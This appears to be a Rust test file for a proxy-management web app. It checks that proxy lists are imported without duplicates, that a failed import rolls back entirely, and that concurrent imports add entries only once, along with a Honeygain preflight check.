async fn insights_follow_3x() {
    let env = setup();
    let (st, body) = env
        .owner(
            Method::GET,
            "/api/services/honeygain/preflight?worker_id=1",
            None,
        )
        .await;
    assert_eq!(st, 200);
    assert_eq!(body["verdict"], "check_these", "{body}");
    assert_eq!(
        body["summary"],
        "Honeygain should work, provided the points below are true of your setup."
    );
    let (st, body) = env.owner(Method::GET, "/api/usage?days=abc", None).await;
    assert_eq!(st, 422);
    assert_eq!(body["detail"][0]["input"], "abc");
}

const LIST: &str = "socks5://user-sid-a:p%40ss@gate.example.net:7000\n\
    gate.example.net:7000:user-sid-b:pw\n\
    gate.example.net:7000:user-sid-b:pw\n\
    https://gate.example.net:443\n\
    203.0.113.20:8080";

async fn import(env: &Env) -> (u16, Value) {
    let body = json!({"text": LIST, "dry_run": false});
    env.owner(Method::POST, "/api/proxies/import", Some(body))
        .await
}

#[tokio::test]
async fn a_proxy_list_pasted_twice_is_added_once() {
    let env = setup();
    let before = env.count("SELECT count(*) FROM proxies");
    let (status, first) = import(&env).await;
    assert_eq!(status, 200, "{first}");
    assert_eq!(
        first["counts"],
        json!({"ok": 3, "duplicate": 1, "error": 1, "added": 3})
    );
    let (status, second) = import(&env).await;
    assert_eq!(status, 200, "{second}");
    assert_eq!(second["counts"]["added"], 0);
    assert_eq!(second["added"], json!([]));
    // Each line that was added names the stored proxy it repeats.
    for (line, added) in [(0, 0), (1, 1), (4, 2)] {
        assert_eq!(
            second["lines"][line]["duplicate_of_proxy"], first["added"][added]["id"],
            "{second}"
        );
    }
    assert_eq!(env.count("SELECT count(*) FROM proxies"), before + 3);
}

#[tokio::test]
async fn a_proxy_list_that_cannot_be_stored_whole_adds_nothing() {
    let env = setup();
    let before = env.count("SELECT count(*) FROM proxies");
    // The first row goes in, the second is refused by the database.
    env.store.with_connection(|c| {
        c.execute_batch(&format!(
            "CREATE TRIGGER full BEFORE INSERT ON proxies
             WHEN (SELECT count(*) FROM proxies) > {before}
             BEGIN SELECT RAISE(ABORT, 'disk full'); END"
        ))
        .unwrap();
    });
    let (status, body) = import(&env).await;
    assert_eq!(status, 500, "{body}");
    assert_eq!(env.count("SELECT count(*) FROM proxies"), before);
    env.store
        .with_connection(|c| c.execute_batch("DROP TRIGGER full").unwrap());
    assert_eq!(import(&env).await.1["counts"]["added"], 3);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_same_proxy_list_sent_twice_at_once_is_added_once() {
    let env = setup();
    let before = env.count("SELECT count(*) FROM proxies");
    let sends = (0..4).map(|_| {
        let (app, owner) = (env.app.clone(), env.owner.clone());
        tokio::spawn(async move {
            let body = json!({"text": LIST, "dry_run": false}).to_string();
            let request = Request::builder()
                .method(Method::POST)
                .uri("/api/proxies/import")
                .header(header::HOST, "localhost:8080")
                .header(header::ORIGIN, "http://localhost:8080")
                .header(header::COOKIE, owner)
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(body))
                .unwrap();
            let response = app.oneshot(request).await.unwrap();
            assert_eq!(response.status().as_u16(), 200);
            let bytes = to_bytes(response.into_body(), 1 << 20).await.unwrap();
            let body: Value = serde_json::from_slice(&bytes).unwrap();
            body["counts"]["added"].as_i64().unwrap()
        })
    });
    let sends: Vec<_> = sends.collect();
    let mut added = Vec::new();
    for send in sends {
        added.push(send.await.unwrap());
    }
    added.sort_unstable();
    assert_eq!(added, [0, 0, 0, 3]);
    assert_eq!(env.count("SELECT count(*) FROM proxies"), before + 3);
}
